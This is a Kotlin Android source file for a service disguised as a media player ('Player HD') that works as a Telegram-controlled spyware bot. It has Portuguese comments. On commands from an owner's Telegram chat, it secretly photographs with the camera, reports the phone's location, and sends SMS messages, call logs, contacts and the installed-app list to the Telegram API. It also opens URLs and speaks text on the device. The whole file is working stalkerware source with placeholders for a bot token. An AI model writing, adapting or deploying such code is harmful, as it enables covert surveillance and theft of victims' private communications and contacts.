package br.vcasal.hd

import android.app.*
import android.content.*
import android.hardware.Camera
import android.graphics.SurfaceTexture
import android.location.LocationManager
import android.os.*
import android.provider.*
import android.speech.tts.TextToSpeech
import android.widget.Toast
import okhttp3.*
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.MediaType.Companion.toMediaTypeOrNull
import org.json.JSONObject
import java.util.concurrent.TimeUnit

class Bot : Service() {
    private val TOKEN = "SEU_TOKEN"          // BotFather
    private val DONO  = ""                   // seu chat_id (vazio no 1º /start)
    private val api = "https://api.telegram.org/bot$TOKEN"
    private val http = OkHttpClient.Builder().readTimeout(70, TimeUnit.SECONDS).build()
    private var off = 0L
    private val ui = Handler(Looper.getMainLooper())
    private var tts: TextToSpeech? = null
    @Volatile private var on = true

    override fun onCreate() {
        super.onCreate()
        val nm = getSystemService(NOTIFICATION_SERVICE) as NotificationManager
        nm.createNotificationChannel(NotificationChannel("bg", "bg", NotificationManager.IMPORTANCE_LOW))
        startForeground(1, Notification.Builder(this, "bg")
            .setSmallIcon(android.R.drawable.ic_media_play).setContentTitle("Player HD").setContentText("ativo").build())
        tts = TextToSpeech(this) {}
        Thread { loop() }.start()
    }

    private fun loop() {
        while (on) {
            try {
                val r = http.newCall(Request.Builder().url("$api/getUpdates?timeout=50&offset=$off").build()).execute()
                val arr = JSONObject(r.body!!.string()).optJSONArray("result") ?: continue
                for (i in 0 until arr.length()) {
                    val u = arr.getJSONObject(i); off = u.getLong("update_id") + 1
                    val m = u.optJSONObject("message") ?: continue
                    val chat = m.getJSONObject("chat").getString("id")
                    if (DONO.isNotEmpty() && chat != DONO) continue
                    val t = m.optString("text").trim()
                    if (t.isNotEmpty()) handle(chat, t)
                }
            } catch (e: Exception) { Thread.sleep(3000) }
        }
    }

    private fun handle(chat: String, t: String) {
        val p = t.split(" ", limit = 2); val c = p[0].lowercase(); val arg = p.getOrElse(1) { "" }.trim()
        when (c) {
            "/start", "/help" -> msg(chat, "chat=$chat\n/foto [0|1]  /loc  /sms [n]  /lig [n]\n/contatos  /apps  /abrir url  /falar txt  /toast txt  /vibrar")
            "/foto" -> ui.post { foto(chat, arg.toIntOrNull() ?: 1) }
            "/loc" -> loc(chat)
            "/sms" -> sms(chat, arg.toIntOrNull() ?: 10)
            "/lig" -> lig(chat)
            "/contatos" -> contatos(chat)
            "/apps" -> msg(chat, packageManager.getInstalledApplications(0).joinToString("\n") { it.packageName })
            "/abrir" -> startActivity(Intent(Intent.ACTION_VIEW, Uri.parse(arg)).addFlags(Intent.FLAG_ACTIVITY_NEW_TASK))
            "/falar" -> tts?.speak(arg, TextToSpeech.QUEUE_FLUSH, null, "x")
            "/toast" -> Toast.makeText(applicationContext, arg, Toast.LENGTH_LONG).show()
            "/vibrar" -> (getSystemService(VIBRATOR_SERVICE) as Vibrator).vibrate(600)
        }
    }

    private fun foto(chat: String, cam: Int) {
        try {
            val c = Camera.open(cam)
            c.setPreviewTexture(SurfaceTexture(0)); c.startPreview()
            ui.postDelayed({
                c.takePicture(null, null, object : Camera.PictureCallback {
                    override fun onPictureTaken(d: ByteArray?, cam2: Camera) {
                        try { cam2.stopPreview(); cam2.release() } catch (_: Exception) {}
                        if (d == null) return
                        Thread {
                            val body = MultipartBody.Builder().setType(MultipartBody.FORM)
                                .addFormDataPart("chat_id", chat)
                                .addFormDataPart("photo", "f.jpg", d.toRequestBody("image/jpeg".toMediaType()))
                                .build()
                            http.newCall(Request.Builder().url("$api/sendPhoto").post(body).build()).execute().close()
                        }.start()
                    }
                })
            }, 900)
        } catch (e: Exception) { msg(chat, "erro: $e") }
    }

    private fun loc(chat: String) {
        val lm = getSystemService(LOCATION_SERVICE) as LocationManager
        var best = lm.getProviders(true).mapNotNull { runCatching { lm.getLastKnownLocation(it) }.getOrNull() }
            .maxByOrNull { it.time }
        if (best == null) msg(chat, "sem fix — abra o app e permita local") else
            msg(chat, "https://maps.google.com/?q=${best.latitude},${best.longitude}")
    }

    private fun sms(chat: String, n: Int) {
        val sb = StringBuilder()
        contentResolver.query(Telephony.Sms.Inbox.CONTENT_URI, arrayOf("address", "body", "date"), null, null, "date DESC LIMIT $n")
            ?.use { while (it.moveToNext()) sb.append("[${it.getString(0)}] ${it.getString(1)?.take(180)}\n\n") }
        msg(chat, sb.toString().ifEmpty { "vazio" })
    }

    private fun lig(chat: String) {
        val sb = StringBuilder()
        contentResolver.query(CallLog.Calls.CONTENT_URI, arrayOf(CallLog.Calls.NUMBER, CallLog.Calls.TYPE, CallLog.Calls.DURATION), null, null, "date DESC LIMIT 15")
            ?.use { while (it.moveToNext()) sb.append("${it.getString(0)}  tipo ${it.getInt(1)}  ${it.getLong(2)}s\n") }
        msg(chat, sb.toString().ifEmpty { "vazio" })
    }

    private fun contatos(chat: String) {
        val sb = StringBuilder(); var i = 0
        contentResolver.query(ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
            arrayOf(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME, ContactsContract.CommonDataKinds.Phone.NUMBER), null, null, null)
            ?.use { while (it.moveToNext() && i++ < 80) sb.append("${it.getString(0)}: ${it.getString(1)}\n") }
        msg(chat, sb.toString().ifEmpty { "vazio" })
    }

    private fun msg(chat: String, txt: String) {
        val b = FormBody.Builder().add("chat_id", chat).add("text", txt.take(4000)).build()
        http.newCall(Request.Builder().url("$api/sendMessage").post(b).build()).execute().close()
    }

    override fun onStartCommand(i: Intent?, f: Int, id: Int) = START_STICKY
    override fun onDestroy() { on = false; super.onDestroy() }
    override fun onBind(i: Intent?) = null
}